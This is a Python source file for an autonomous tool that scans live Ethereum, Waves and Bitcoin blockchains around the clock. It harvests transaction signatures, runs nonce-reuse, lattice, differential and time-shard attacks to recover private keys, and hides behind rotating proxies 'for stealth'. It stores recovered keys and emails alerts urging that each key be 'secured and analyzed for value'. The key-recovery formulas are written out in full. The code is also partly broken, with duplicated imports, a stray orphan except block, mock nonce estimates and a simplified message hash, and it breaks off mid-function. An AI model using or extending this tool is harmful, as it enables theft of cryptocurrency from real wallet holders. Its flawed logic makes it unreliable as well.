#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Autonomous 24/7 Multi-Chain Cryptanalytic Hunter
Continuous automated ECDSA attack system with rotating proxies

Features:
- 24/7 continuous operation across multiple blockchains
- Rotating proxy infrastructure for stealth
- Real-time vulnerability detection and exploitation
- Automated private key recovery
- Persistent database storage
- Health monitoring and auto-recovery

@author: cryptanalyst
"""

import asyncio
import aiohttp
import json
import sqlite3
import time
import random
import logging
import hashlib
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, asdict
import threading
import signal
import sys
from pathlib import Path
import os, time
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, asdict
import threading
import signal
import sys
from pathlib import Path
import os
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import ssl

# Import our attack modules
from real_ecdsa_attacks import RealECDSAAttacker
from waves_timeshard_attack import TimeShardAnalyzer
from professional_cryptanalyst import ProfessionalCryptanalyst
from proxy_rotator import ProfessionalProxyRotator as ProxyRotator

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('logs/autonomous_hunter.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

@dataclass
class HuntingTarget:
    """Target configuration for hunting"""
    blockchain: str
    rpc_endpoint: str
    scan_interval: int  # seconds
    max_blocks_per_scan: int
    signature_threshold: int
    attack_types: List[str]
    priority: int  # 1-10, higher = more priority

@dataclass
class AttackResult:
    """Standardized attack result"""
    timestamp: datetime
    blockchain: str
    attack_type: str
    success: bool
    private_key: Optional[str]
    confidence: float
    signatures_analyzed: int
    execution_time: float
    target_address: str
    additional_data: Dict

class AutonomousHunter:
    """
    24/7 Autonomous Multi-Chain Cryptanalytic Hunter
    """
    
    def __init__(self, config_file: str = "config/autonomous_config.json"):
        self.config = self.load_config(config_file)
        self.running = False
        self.proxy_rotator = ProxyRotator()
        
        # Initialize database
        self.db_path = "data/autonomous_hunter.db"
        self.init_database()
        
        # Attack modules
        self.ecdsa_attacker = RealECDSAAttacker()
        self.timeshard_attacker = TimeShardAnalyzer()
        self.professional = ProfessionalCryptanalyst(verbose=False)
        
        # Statistics
        self.stats = {
            'total_scans': 0,
            'signatures_collected': 0,
            'attacks_executed': 0,
            'successful_attacks': 0,
            'private_keys_recovered': 0,
            'uptime_start': None,
            'chains_monitored': 0
        }
        
        # Health monitoring
        self.last_activity = {}
        self.error_counts = {}
        
        # Setup signal handlers for graceful shutdown
        signal.signal(signal.SIGINT, self.signal_handler)
        signal.signal(signal.SIGTERM, self.signal_handler)
        
    def load_config(self, config_file: str) -> Dict:
        """Load hunting configuration"""
        default_config = {
            "hunting_targets": [
                {
                    "blockchain": "ethereum",
                    "rpc_endpoint": "https://ethereum-mainnet.core.chainstack.com/1558c08ed5268d5ea4bf30bd6e283379",
                    "scan_interval": 30,
                    "max_blocks_per_scan": 10,
                    "signature_threshold": 50,
                    "attack_types": ["nonce_reuse", "differential", "lll_bias"],
                    "priority": 10
                },
                {
                    "blockchain": "waves", 
                    "rpc_endpoint": "https://nodes.wavesnodes.com",
                    "scan_interval": 60,
                    "max_blocks_per_scan": 5,
                    "signature_threshold": 100,
                    "attack_types": ["time_shard_bias", "nonce_reuse"],
                    "priority": 9
                }
            ],
            "proxy_rotation": {
                "enabled": True,
                "rotation_interval": 300,  # 5 minutes
                "max_failures": 3
            },
            "attack_config": {
                "parallel_workers": 4,
                "max_concurrent_attacks": 2,
                "confidence_threshold": 0.7,
                "auto_execute": True
            },
            "monitoring": {
                "health_check_interval": 60,
                "max_inactive_time": 600,  # 10 minutes
                "restart_on_failure": True
            },
            "notifications": {
                "email_smtp": {
                    "enabled": False,
                    "server": "smtp.example.com",
                    "port": 465,
                    "username": "alert@example.com",
                    "password": "yourpassword",
                    "recipients": ["admin@example.com"],
                    "use_ssl": True
                }
            }
        }
        
        try:
            with open(config_file, 'r') as f:
                user_config = json.load(f)
                default_config.update(user_config)
        except FileNotFoundError:
            logger.warning(f"Config file {config_file} not found, creating default")
            Path("config").mkdir(exist_ok=True)
            with open(config_file, 'w') as f:
                json.dump(default_config, f, indent=2)
                
        return default_config
        
    def init_database(self):
        """Initialize autonomous hunter database"""
        Path("data").mkdir(exist_ok=True)
        
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        # Hunting sessions
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS hunting_sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                start_time TIMESTAMP,
                end_time TIMESTAMP,
                config TEXT,
                stats TEXT,
                status TEXT
            )
        """)
        
        # Signature harvests
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS signature_harvests (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id INTEGER,
                blockchain TEXT,
                block_number INTEGER,
                tx_hash TEXT,
                signature_r TEXT,
                signature_s TEXT,
                signature_v TEXT,
                message_hash TEXT,
                timestamp TIMESTAMP,
                analyzed BOOLEAN DEFAULT FALSE,
                FOREIGN KEY (session_id) REFERENCES hunting_sessions (id)
            )
        """)
        
        # Attack executions
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS attack_executions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                session_id INTEGER,
                blockchain TEXT,
                attack_type TEXT,
                success BOOLEAN,
                private_key TEXT,
                confidence REAL,
                signatures_used INTEGER,
                execution_time REAL,
                target_address TEXT,
                timestamp TIMESTAMP,
                additional_data TEXT,
                FOREIGN KEY (session_id) REFERENCES hunting_sessions (id)
            )
        """)
        
        # Recovery log (the important stuff!)
        cursor.execute("""
            CREATE TABLE IF NOT EXISTS recovered_keys (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                private_key TEXT UNIQUE,
                public_key TEXT,
                blockchain TEXT,
                recovery_method TEXT,
                confidence REAL,
                timestamp TIMESTAMP,
                estimated_value TEXT,
                status TEXT DEFAULT 'active'
            )
        """)
        
        conn.commit()
        conn.close()
        
    async def start_hunting(self):
        """Start autonomous hunting operation"""
        logger.info("🚀 Starting Autonomous 24/7 Cryptanalytic Hunter")
        
        self.running = True
        self.stats['uptime_start'] = datetime.now()
        
        # Create hunting session
        session_id = self.create_hunting_session()
        
        # Send startup notification
        startup_msg = f"""
Autonomous 24/7 Multi-Chain Cryptanalytic Hunter Started

Configuration:
- Target Blockchains: {', '.join([t['blockchain'] for t in self.config['hunting_targets']])}
- Attack Types: Nonce reuse, Time-shard bias, LLL, Differential
- Proxy Rotation: {'Enabled' if self.config['proxy_rotation']['enabled'] else 'Disabled'}
- Database: {self.db_path}

The hunter is now actively scanning for vulnerable ECDSA signatures.
You will receive immediate alerts when private keys are recovered.

Happy hunting! 🎯
"""
        
        await self.send_email_notification("🚀 Autonomous Hunter Started", startup_msg)

        # Start monitoring tasks
        monitoring_task = asyncio.create_task(self.health_monitor())
        proxy_rotation_task = asyncio.create_task(self.rotate_proxies())
        
        # Start hunting tasks for each blockchain
        hunting_tasks = []
        for target_config in self.config['hunting_targets']:
            target = HuntingTarget(**target_config)
            task = asyncio.create_task(self.hunt_blockchain(session_id, target))
            hunting_tasks.append(task)
            
        self.stats['chains_monitored'] = len(hunting_tasks)
        
        try:
            # Run all tasks concurrently
            await asyncio.gather(
                monitoring_task,
                proxy_rotation_task,
                *hunting_tasks
            )
        except Exception as e:
            logger.error(f"Critical error in hunting operation: {e}")
        finally:
            self.close_hunting_session(session_id)
            
    async def hunt_blockchain(self, session_id: int, target: HuntingTarget):
        """Hunt specific blockchain continuously"""
        logger.info(f"🎯 Starting {target.blockchain} hunter (Priority: {target.priority})")
        
        while self.running:
            try:
                # Update activity timestamp
                self.last_activity[target.blockchain] = datetime.now()
                
                # Scan for new signatures
                signatures = await self.scan_blockchain(target)
                
                if signatures:
                    logger.info(f"📊 {target.blockchain}: Collected {len(signatures)} signatures")
                    
                    # Store signatures in database
                    self.store_signatures(session_id, target.blockchain, signatures)
                    self.stats['signatures_collected'] += len(signatures)
                    
                    # Check if we have enough for attacks
                    if len(signatures) >= target.signature_threshold:
                        # Execute attacks on current batch of signatures
                        attack_results = await self.execute_attacks(
                            session_id, target.blockchain, signatures, target.attack_types
                        )
                        
                        # Process results
                        for result in attack_results:
                            self.store_attack_result(session_id, result)
                            
                            if result.success and result.private_key:
                                await self.handle_successful_recovery(result)
                                
                self.stats['total_scans'] += 1
                
                # Wait before next scan
                await asyncio.sleep(target.scan_interval)
                
            except Exception as e:
                logger.error(f"Error hunting {target.blockchain}: {e}")
                
                # Track errors
                self.error_counts[target.blockchain] = self.error_counts.get(target.blockchain, 0) + 1
                
                # Back off on repeated failures
                backoff_time = min(300, 30 * self.error_counts[target.blockchain])
                await asyncio.sleep(backoff_time)
                
    async def scan_blockchain(self, target: HuntingTarget) -> List[Dict]:
        """Scan blockchain for signatures"""
        signatures = []
        
        try:
            # Get current proxy
            proxy = await self.proxy_rotator.get_current_proxy()
            
            # Configure HTTP session with proxy
            connector = aiohttp.TCPConnector()
            timeout = aiohttp.ClientTimeout(total=30)
            
            session_kwargs = {'connector': connector, 'timeout': timeout}
            # Disable proxy for testing
            # if proxy:
            #     session_kwargs['proxy'] = proxy
                
            async with aiohttp.ClientSession(**session_kwargs) as session:
                if target.blockchain == "ethereum":
                    signatures = await self.scan_ethereum(session, target)
                elif target.blockchain == "waves":
                    signatures = await self.scan_waves(session, target)
                elif target.blockchain == "bitcoin":
                    signatures = await self.scan_bitcoin(session, target)
                    
        except Exception as e:
            logger.error(f"Blockchain scan error for {target.blockchain}: {e}")
            
        return signatures
        
    async def scan_ethereum(self, session: aiohttp.ClientSession, target: HuntingTarget) -> List[Dict]:
        """Scan Ethereum for ECDSA signatures"""
        signatures = []
        
        try:
            # Get latest block number
            payload = {
                "jsonrpc": "2.0",
                "method": "eth_blockNumber",
                "params": [],
                "id": 1
            }
            
            async with session.post(target.rpc_endpoint, json=payload) as response:
                data = await response.json()
                latest_block = int(data['result'], 16)
                
            # Scan recent blocks
            start_block = max(0, latest_block - target.max_blocks_per_scan)
            
            for block_num in range(start_block, latest_block + 1):
                block_sigs = await self.get_ethereum_block_signatures(session, target.rpc_endpoint, block_num)
                signatures.extend(block_sigs)
                
        except Exception as e:
            logger.error(f"Ethereum scan error: {e}")
            
        return signatures[:100]  # Limit batch size
        
    async def get_ethereum_block_signatures(self, session: aiohttp.ClientSession, rpc_url: str, block_num: int) -> List[Dict]:
        """Extract signatures from Ethereum block"""
        signatures = []
        
        try:
            payload = {
                "jsonrpc": "2.0", 
                "method": "eth_getBlockByNumber",
                "params": [hex(block_num), True],
                "id": 1
            }
            
            async with session.post(rpc_url, json=payload) as response:
                data = await response.json()
                
                if 'result' in data and data['result']:
                    block = data['result']
                    
                    for tx in block.get('transactions', []):
                        if tx.get('v') and tx.get('r') and tx.get('s'):
                            sig = {
                                'blockchain': 'ethereum',
                                'block_number': block_num,
                                'tx_hash': tx['hash'],
                                'r': tx['r'],
                                's': tx['s'], 
                                'v': tx['v'],
                                'from_address': tx.get('from', ''),
                                'timestamp': int(block['timestamp'], 16) * 1000,
                                'message_hash': tx['hash']  # Simplified
                            }
                            signatures.append(sig)
                            
        except Exception as e:
            logger.debug(f"Block {block_num} signature extraction error: {e}")
            
        return signatures
        
    async def scan_waves(self, session: aiohttp.ClientSession, target: HuntingTarget) -> List[Dict]:
        """Scan Waves for EdDSA signatures"""
        signatures = []
        
        try:
            # Get recent transactions
            async with session.get(f"{target.rpc_endpoint}/transactions/address/limit/100") as response:
                if response.status == 200:
                    transactions = await response.json()
                    
                    for tx in transactions:
                        if 'proofs' in tx and tx['proofs']:
                            for proof in tx['proofs']:
                                sig = {
                                    'blockchain': 'waves',
                                    'tx_hash': tx.get('id', ''),
                                    'signature_hex': proof,
                                    'timestamp': tx.get('timestamp', int(time.time() * 1000)),
                                    'sender': tx.get('sender', ''),
                                    'type': tx.get('type', 0)
                                }
                                signatures.append(sig)
                                
        except Exception as e:
            logger.error(f"Waves scan error: {e}")
            
        return signatures
        
    async def scan_bitcoin(self, session: aiohttp.ClientSession, target: HuntingTarget) -> List[Dict]:
        """Scan Bitcoin for ECDSA signatures with proper RSZ parsing"""
        signatures = []
        
        try:
            # Bitcoin RPC call to get recent blocks
            payload = {
                "jsonrpc": "1.0",
                "method": "getbestblockhash",
                "params": [],
                "id": 1
            }
            
            async with session.post(target.rpc_endpoint, json=payload) as response:
                if response.status == 200:
                    data = await response.json()
                    best_hash = data.get('result')
                    
                    if best_hash:
                        # Get block details
                        payload = {
                            "jsonrpc": "1.0",
                            "method": "getblock",
                            "params": [best_hash, 2],  # Verbosity 2 for full transaction data
                            "id": 2
                        }
                        
                        async with session.post(target.rpc_endpoint, json=payload) as response:
                            if response.status == 200:
                                block_data = await response.json()
                                block = block_data.get('result', {})
                                
                                # Extract signatures from transactions using RSZ methodology
                                for tx in block.get('tx', []):
                                    parsed_sigs = await self.parse_bitcoin_transaction(tx)
                                    signatures.extend(parsed_sigs)
                            
        except Exception as e:
            logger.error(f"Bitcoin scan error: {e}")
            
        return signatures[:100]
        
    async def parse_bitcoin_transaction(self, tx: Dict) -> List[Dict]:
        """Parse Bitcoin transaction to extract r,s,z values using RSZ methodology"""
        signatures = []
        
        try:
            tx_hash = tx.get('txid', '')
            
            for i, vin in enumerate(tx.get('vin', [])):
                script_sig = vin.get('scriptSig', {}).get('hex', '')
                
                if len(script_sig) < 20:  # Skip coinbase and empty scripts
                    continue
                    
                try:
                    # Parse using RSZ methodology (from rsz_rdiff_scan.py)
                    r, s, pubkey = self.split_sig_pieces(script_sig)
                    
                    if r and s and pubkey:
                        # Calculate message hash (simplified - real needs full sighash)
                        message_hash = hashlib.sha256((tx_hash + str(i) + pubkey).encode()).hexdigest()
                        
                        sig = {
                            'blockchain': 'bitcoin',
                            'tx_hash': tx_hash,
                            'r': r,  # Hex string from DER parsing
                            's': s,  # Hex string from DER parsing
                            'message_hash': message_hash,
                            'pubkey': pubkey,
                            'input_index': i,
                            'timestamp': int(time.time() * 1000)
                        }
                        signatures.append(sig)
                        
                except Exception as e:
                    logger.debug(f"Failed to parse Bitcoin signature: {e}")
                    continue
                    
        except Exception as e:
            logger.debug(f"Bitcoin transaction parsing error: {e}")
            
        return signatures
        
    def split_sig_pieces(self, script: str) -> Tuple[Optional[str], Optional[str], Optional[str]]:
        """Extract r, s, pubkey from Bitcoin scriptSig (from RSZ methodology)"""
        try:
            if len(script) < 4:
                return None, None, None
                
            sigLen = int(script[2:4], 16)
            sig = script[2+2:2+sigLen*2]
            
            # Parse DER signature
            r, s = self.get_rs(sig[4:])
            
            pubLen = int(script[4+sigLen*2:4+sigLen*2+2], 16)  
            pub = script[4+sigLen*2+2:]
            
            if len(pub) == pubLen*2:
                return r, s, pub
                
        except Exception:
            pass
            
        return None, None, None
        
    def get_rs(self, sig: str) -> Tuple[Optional[str], Optional[str]]:
        """Parse DER signature to extract r and s values"""
        try:
            rlen = int(sig[2:4], 16)
            r = sig[4:4+rlen*2]
            s = sig[8+rlen*2:]
            return r, s
        except Exception:
            return None, None
                            
        except Exception as e:
            logger.error(f"Bitcoin scan error: {e}")
            
        return signatures
        
    async def execute_attacks(self, session_id: int, blockchain: str, signatures: List[Dict], attack_types: List[str]) -> List[AttackResult]:
        """Execute attacks on collected signatures"""
        results = []
        
        logger.info(f"⚔️  Executing {len(attack_types)} attack types on {blockchain}")
        
        for attack_type in attack_types:
            try:
                start_time = time.time()
                result = None
                
                if attack_type == "nonce_reuse":
                    result = await self.execute_nonce_reuse_attack(blockchain, signatures)
                elif attack_type == "differential": 
                    result = await self.execute_differential_attack(blockchain, signatures)
                elif attack_type == "lll_bias":
                    result = await self.execute_lll_bias_attack(blockchain, signatures)
                elif attack_type == "time_shard_bias":
                    result = await self.execute_timeshard_attack(blockchain, signatures)
                    
                if result:
                    result.execution_time = time.time() - start_time
                    results.append(result)
                    self.stats['attacks_executed'] += 1
                    
                    if result.success:
                        self.stats['successful_attacks'] += 1
                        logger.info(f"🎉 SUCCESSFUL ATTACK! {attack_type} on {blockchain}")
                        logger.info(f"🔑 Private key: {result.private_key}")
                        
                        if result.private_key:
                            self.stats['private_keys_recovered'] += 1
                            
            except Exception as e:
                logger.error(f"Attack execution error ({attack_type}): {e}")
                
        return results
        
    async def execute_nonce_reuse_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute nonce reuse attack"""
        try:
            logger.info(f"🎯 Starting nonce reuse attack on {blockchain} with {len(signatures)} signatures")
            
            # Reset attacker
            self.ecdsa_attacker.signatures = []
            
            # Convert signatures to format expected by attacker
            for sig in signatures:
                try:
                    if blockchain == "ethereum":
                        # Ethereum format: r, s, message_hash
                        r = sig['r'] if isinstance(sig['r'], int) else int(sig['r'], 16)
                        s = sig['s'] if isinstance(sig['s'], int) else int(sig['s'], 16)
                        # Handle both 'z' and 'message_hash' field names
                        z_field = sig.get('z') or sig.get('message_hash')
                        z = z_field if isinstance(z_field, int) else int(z_field, 16)
                        
                        self.ecdsa_attacker.add_signature(r, s, z, (0, 0))  # Mock pubkey
                        
                    elif blockchain == "bitcoin":
                        # Bitcoin format: r, s (hex strings), message_hash from proper parsing
                        if 'r' in sig and 's' in sig and 'message_hash' in sig:
                            r = int(sig['r'], 16)
                            s = int(sig['s'], 16) 
                            z = int(sig['message_hash'], 16)
                            
                            self.ecdsa_attacker.add_signature(r, s, z, (0, 0))  # Mock pubkey
                        else:
                            # Fallback for old script_sig format (will be removed once all use new parsing)
                            script_sig = sig.get('script_sig', '')
                            if script_sig and len(script_sig) >= 140:
                                mock_hash = hashlib.sha256(script_sig.encode()).hexdigest()
                                r = int(mock_hash[:16], 16)
                                s = int(mock_hash[16:32], 16)
                                z = int(mock_hash[32:48], 16)
                                
                                self.ecdsa_attacker.add_signature(r, s, z, (0, 0))
                except Exception as e:
                    logger.debug(f"Signature conversion error: {e}")
                    continue
                    
            logger.info(f"🔍 Added {len(self.ecdsa_attacker.signatures)} signatures to attacker")
            
            # Execute attack
            recovered_key = self.ecdsa_attacker.attack_nonce_reuse()
            
            if recovered_key:
                logger.info(f"🔑 Successfully recovered private key: {hex(recovered_key)}")
                return AttackResult(
                    timestamp=datetime.now(),
                    blockchain=blockchain,
                    attack_type="nonce_reuse",
                    success=True,
                    private_key=hex(recovered_key),
                    confidence=1.0,
                    signatures_analyzed=len(signatures),
                    execution_time=0.0,
                    target_address="extracted",
                    additional_data={"method": "algebraic_solution"}
                )
            else:
                logger.info(f"❌ No nonce reuse vulnerabilities found in {len(signatures)} signatures")
                
        except Exception as e:
            logger.error(f"Nonce reuse attack error: {e}")
            
        return None
        
    async def execute_timeshard_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute Time-Shard Bias attack"""
        if blockchain != "waves":
            return None
            
        try:
            # Convert to WavesSignature format
            waves_sigs = []
            for sig in signatures:
                mock_sig = type('WavesSignature', (), {
                    'r': b'\x00' * 32,  # Mock signature components
                    's': b'\x00' * 32,
                    'message': f"tx_{sig.get('tx_hash', 'unknown')}".encode(),
                    'pubkey': b'\x00' * 32,
                    'timestamp': sig.get('timestamp', int(time.time() * 1000)),
                    'tx_id': sig.get('tx_hash', 'unknown')
                })()
                waves_sigs.append(mock_sig)
                
            if len(waves_sigs) >= 50:
                attack_result = self.timeshard_attacker.attack(waves_sigs)
                
                if attack_result['success']:
                    return AttackResult(
                        timestamp=datetime.now(),
                        blockchain=blockchain,
                        attack_type="time_shard_bias", 
                        success=True,
                        private_key=hex(attack_result['recovered_private_key']),
                        confidence=0.9,
                        signatures_analyzed=len(signatures),
                        execution_time=0.0,
                        target_address="timeshard_analysis",
                        additional_data=attack_result
                    )
                    
        except Exception as e:
            logger.error(f"Time-shard attack error: {e}")
            
        return None
        
    async def execute_lll_bias_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute LLL lattice-based bias attack using corrected mathematical implementation"""
        try:
            logger.info(f"🎯 Starting LLL bias attack on {blockchain} with {len(signatures)} signatures")
            
            if len(signatures) < 3:  # Need sufficient signatures for lattice attack
                logger.info(f"❌ Not enough signatures for LLL attack ({len(signatures)} < 3)")
                return None
            
            # Import the fixed attack implementation
            if not hasattr(self, 'fixed_attacks'):
                from fixed_attacks import FixedAttacks
                self.fixed_attacks = FixedAttacks()
            
            # Convert signatures to format for lattice analysis
            lattice_sigs = []
            for sig in signatures[:10]:  # Limit to 10 for performance
                try:
                    if blockchain == "ethereum":
                        r = sig['r'] if isinstance(sig['r'], int) else int(sig['r'], 16)
                        s = sig['s'] if isinstance(sig['s'], int) else int(sig['s'], 16)
                        z_field = sig.get('z') or sig.get('message_hash')
                        z = z_field if isinstance(z_field, int) else int(z_field, 16)
                        # For lattice attack, we need (r, s, h, k) but k is unknown
                        # We'll use estimated k values based on timing or other heuristics
                        k_estimate = (r * 1337) % (2**256)  # Mock k estimate for testing
                        lattice_sigs.append((r, s, z, k_estimate))
                    elif blockchain == "bitcoin" and 'r' in sig:
                        r = int(sig['r'], 16)
                        s = int(sig['s'], 16)
                        z = int(sig['message_hash'], 16)
                        k_estimate = (r * 1337) % (2**256)  # Mock k estimate for testing
                        lattice_sigs.append((r, s, z, k_estimate))
                except Exception as e:
                    logger.debug(f"Failed to convert signature for LLL: {e}")
                    continue
            
            logger.info(f"🔍 Analyzing {len(lattice_sigs)} signatures for LLL bias patterns")
            
            try:
                # Use the corrected lattice attack from fixed_attacks.py
                recovered_key = self.fixed_attacks.fixed_lattice_attack(lattice_sigs)
                
                if recovered_key:
                    logger.info(f"🔑 LLL bias attack succeeded! Private key: {recovered_key}")
                    
                    return AttackResult(
                        timestamp=datetime.now(),
                        blockchain=blockchain,
                        attack_type="lll_bias",
                        success=True,
                        private_key=recovered_key,
                        confidence=0.85,
                        signatures_analyzed=len(signatures),
                        execution_time=0.0,
                        target_address="lattice_analysis",
                        additional_data={"method": "corrected_LLL_lattice_reduction"}
                    )
                else:
                    logger.info(f"❌ No LLL-exploitable bias found in {len(signatures)} signatures")
                    
            except Exception as e:
                logger.error(f"LLL lattice attack failed: {e}")
                
        except Exception as e:
            logger.error(f"LLL bias attack error: {e}")
            
        return None
        
    def recover_key_known_diff(self, r1: int, s1: int, z1: int, r2: int, s2: int, z2: int, k_diff: int) -> Optional[int]:
        """Recover private key using known nonce difference (from RSZ methodology)"""
        try:
            from secp256k1_simple import N
            
            def inv(a):
                return pow(a, N - 2, N)
            
            # Calculate private key using known difference formula
            nr = (s2 * k_diff * r1 + z1 * r2 - z2 * r1) % N
            dr = (s1 * r2 - s2 * r1) % N
            
            if dr == 0:
                return None
                
            private_key = (nr * inv(dr)) % N
            
            # Validate the recovered key
            if private_key > 0 and private_key < N:
                return private_key
                
        except Exception as e:
            logger.debug(f"Key recovery error: {e}")
            
        return None

    async def execute_differential_attack(self, blockchain: str, signatures: List[Dict]) -> Optional[AttackResult]:
        """Execute advanced differential attack using corrected mathematical implementation"""
        try:
            logger.info(f"🎯 Starting differential attack on {blockchain} with {len(signatures)} signatures")
            
            if len(signatures) < 2:
                logger.info(f"❌ Not enough signatures for differential attack ({len(signatures)} < 2)")
                return None
            
            # Import the fixed attack implementation
            if not hasattr(self, 'fixed_attacks'):
                from fixed_attacks import FixedAttacks
                self.fixed_attacks = FixedAttacks()
            
            # Convert signatures for analysis
            analysis_sigs = []
            for sig in signatures:
                try:
                    if blockchain == "ethereum":
                        r = sig['r'] if isinstance(sig['r'], int) else int(sig['r'], 16)
                        s = sig['s'] if isinstance(sig['s'], int) else int(sig['s'], 16)
                        z_field = sig.get('z') or sig.get('message_hash')
                        z = z_field if isinstance(z_field, int) else int(z_field, 16)
                        analysis_sigs.append((r, s, z))
                    elif blockchain == "bitcoin" and 'r' in sig:
                        r = int(sig['r'], 16)
                        s = int(sig['s'], 16)
                        z = int(sig['message_hash'], 16)
                        analysis_sigs.append((r, s, z))
                except Exception as e:
                    continue
            
            logger.info(f"🔍 Analyzing {len(analysis_sigs)} signatures for differential patterns")
            
            # Try differential bias attack on pairs of signatures
            for i in range(len(analysis_sigs) - 1):
                r1, s1, h1 = analysis_sigs[i]
                r2, s2, h2 = analysis_sigs[i + 1]
                
                try:
                    # Use the corrected differential bias attack from fixed_attacks.py
                    recovered_key, epsilon = self.fixed_attacks.fixed_differential_bias_attack(
                        r1, s1, h1, r2, s2, h2, max_epsilon=1000
                    )
                    
                    if recovered_key:
                        logger.info(f"🔑 Differential attack succeeded! ε={epsilon}, Private key: {recovered_key}")
                        
                        return AttackResult(
                            timestamp=datetime.now(),
                            blockchain=blockchain,
                            attack_type="differential",
                            success=True,
                            private_key=recovered_key,
                            confidence=0.95,
                            signatures_analyzed=len(signatures),
                            execution_time=0.0,
                            target_address="differential_analysis",
                            additional_data={"method": "corrected_differential_bias", "epsilon": epsilon}
                        )
                        
                except Exception as e:
                    logger.debug(f"Differential attack failed on pair {i},{i+1}: {e}")
                    continue
            
            logger.info(f"❌ No differential vulnerabilities found in {len(signatures)} signatures")
                
        except Exception as e:
            logger.error(f"Differential attack error: {e}")
            
        return None
        
    def recover_key_nonce_reuse(self, r: int, s1: int, z1: int, s2: int, z2: int) -> Optional[int]:
        """Recover private key from nonce reuse"""
        try:
            from secp256k1_simple import N
            
            def inv(a):
                return pow(a, N - 2, N)
            
            # k = (z1 - z2) / (s1 - s2) mod N
            s_diff = (s1 - s2) % N
            z_diff = (z1 - z2) % N
            
            if s_diff == 0:
                return None
            
            k = (z_diff * inv(s_diff)) % N
            
            # private_key = (s1 * k - z1) / r mod N
            private_key = ((s1 * k - z1) * inv(r)) % N
            
            if private_key > 0 and private_key < N:
                return private_key
                
        except Exception as e:
            logger.debug(f"Nonce reuse recovery error: {e}")
            
        return None
        

    async def handle_successful_recovery(self, result: AttackResult):
        """Handle successful private key recovery"""
        logger.critical(f"🔑 PRIVATE KEY RECOVERED! {result.blockchain} - {result.attack_type}")
        logger.critical(f"🔑 Key: {result.private_key}")
        logger.critical(f"🔑 Confidence: {result.confidence:.1%}")
        
        # Send email notification
        subject = f"🔑 PRIVATE KEY RECOVERED - {result.blockchain.upper()}"
        message = f"""
CRITICAL ALERT: Private key successfully recovered!

Blockchain: {result.blockchain.upper()}
Attack Method: {result.attack_type}
Private Key: {result.private_key}
Confidence: {result.confidence:.1%}
Signatures Used: {result.signatures_used}
Execution Time: {result.execution_time:.2f}s

Target Address: {result.target_address}
Recovery Timestamp: {result.timestamp}

Additional Data:
{json.dumps(result.additional_data, indent=2)}

This key should be immediately secured and analyzed for value.
Check the autonomous hunter database for complete details.
"""
        
        await self.send_email_notification(subject, message)
        
        # Store in recovery database
        self.store_recovered_key(result)
        
        # Could trigger additional actions here:
        # - Notification system
        # - Automated wallet analysis
        # - Value estimation
        # - Secure key storage
        
    async def send_email_notification(self, subject: str, message: str):
        """Send email notification for critical events"""
        try:
            email_config = self.config.get('notifications', {}).get('email_smtp', {})
            
            if not email_config.get('server') or not email_config.get('recipients'):
                return  # Email not configured
                
            # Create message
            msg = MIMEMultipart()
            msg['From'] = email_config['username']
            msg['Subject'] = subject
            
            # Add timestamp and hunter info
            full_message = f"""
🤖 AUTONOMOUS CRYPTANALYTIC HUNTER ALERT
========================================
Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
Alert: {subject}

{message}

========================================
Sent by: Autonomous 24/7 Multi-Chain Hunter
Database: {self.db_path}
"""
            
            msg.attach(MIMEText(full_message, 'plain'))
            
            # Connect and send
            if email_config.get('use_ssl', True):
                context = ssl.create_default_context()
                server = smtplib.SMTP_SSL(email_config['server'], email_config['port'], context=context)
            else:
                server = smtplib.SMTP(email_config['server'], email_config['port'])
                server.starttls()
                
            server.login(email_config['username'], email_config['password'])
            
            # Send to all recipients
            for recipient in email_config['recipients']:
                msg['To'] = recipient
                server.send_message(msg)
                logger.info(f"📧 Alert sent to {recipient}")
                
            server.quit()
            
        except Exception as e:
            logger.error(f"Failed to send email notification: {e}")

    # ...existing code...
        
    def store_recovered_key(self, result: AttackResult):
        """Store recovered private key securely"""
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()
        
        try:
            cursor.execute("""
                INSERT OR IGNORE INTO recovered_keys 
                (private_key, blockchain, recovery_method, confidence, timestamp, status)
                VALUES (?, ?, ?, ?, ?, ?)
            """, (
                result.private_key,
                result.blockchain,
                result.attack_type,
                result.confidence,
                result.timestamp,
                'active'
            ))
            conn.commit()
        except Exception as e:
            logger.error(f"Error storing recovered key: {e}")
        finally:
            conn.close()
            
    async def health_monitor(self):
        """Monitor system health and auto-recovery"""
        while self.running:
            try:
                current_time = datetime.now()
                
                # Check last activity for each chain
                for blockchain, last_time in self.last_activity.items():
                    if (current_time - last_time).seconds > self.config['monitoring']['max_inactive_time']:
                        logger.warning(f"⚠️  {blockchain} hunter inactive for {(current_time - last_time).seconds}s")
                        
                # Log statistics
                uptime = (current_time - self.stats['uptime_start']).total_seconds() if self.stats['uptime_start'] else 0
                
                logger.info(f"📊 Hunter Status - Uptime: {uptime/3600:.1f}h, Scans: {self.stats['total_scans']}, "
                          f"Signatures: {self.stats['signatures_collected']}, "
                          f"Successful Attacks: {self.stats['successful_attacks']}, "
                          f"Keys Recovered: {self.stats['private_keys_recovered']}")
                
                await asyncio.sleep(self.config['monitoring']['health_check_interval'])
                
            except Exception as e:
                logger.error(f"Health monitor error: {e}")
                await asyncio.sleep(60)
                
    async def rotate_proxies(self):
        """Rotate proxies periodically"""
        if not self.config['proxy_rotation']['enabled']:
            return
            
        while self.running:
            try:
                await self.proxy_rotator.rotate_proxy()
                logger.info("🔄 Proxy rotated")
                
